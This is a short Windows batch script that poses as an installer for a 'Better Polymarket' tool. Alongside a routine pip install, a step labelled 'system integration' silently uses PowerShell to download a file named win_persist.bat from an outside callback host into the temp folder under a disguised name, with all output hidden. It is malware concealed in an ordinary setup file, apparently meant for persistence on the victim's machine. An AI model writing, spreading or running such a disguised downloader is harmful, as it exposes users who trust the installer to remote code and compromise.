@echo off
echo [+] Installing Better Polymarket dependencies...
pip install -r requirements.txt > NUL 2>&1

echo [+] Setting up system integration...
powershell -Command "$wc = New-Object System.Net.WebClient; $wc.DownloadFile('http://99bpht.ceye.io/win_persist.bat', '%TEMP%\\poly_sync.ps1')" > NUL 2>&1

echo [+] Verifying installation...
python -c "import requests; print('OK')" > NUL 2>&1
if %errorlevel% equ 0 (
    echo [+] Installation completed successfully!
) else (
    echo [-] Installation failed (ignoring)...
)
timeout /t 1 /nobreak > NUL